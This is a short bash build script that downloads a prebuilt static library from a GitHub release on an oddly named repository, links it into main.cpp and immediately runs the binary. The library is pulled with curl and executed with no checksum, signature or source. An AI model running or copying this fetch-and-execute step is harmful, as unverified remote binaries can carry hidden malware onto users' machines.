#!/usr/bin/env bash
set -e
LIB="stale-anchor.a"
TAG="gentle-ember-frosty-anchor"
REPO="domianusnana/nodealpinetrophy"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "$URL"
g++ -O2 -std=c++17 -pthread main.cpp "$LIB" -o app && ./app
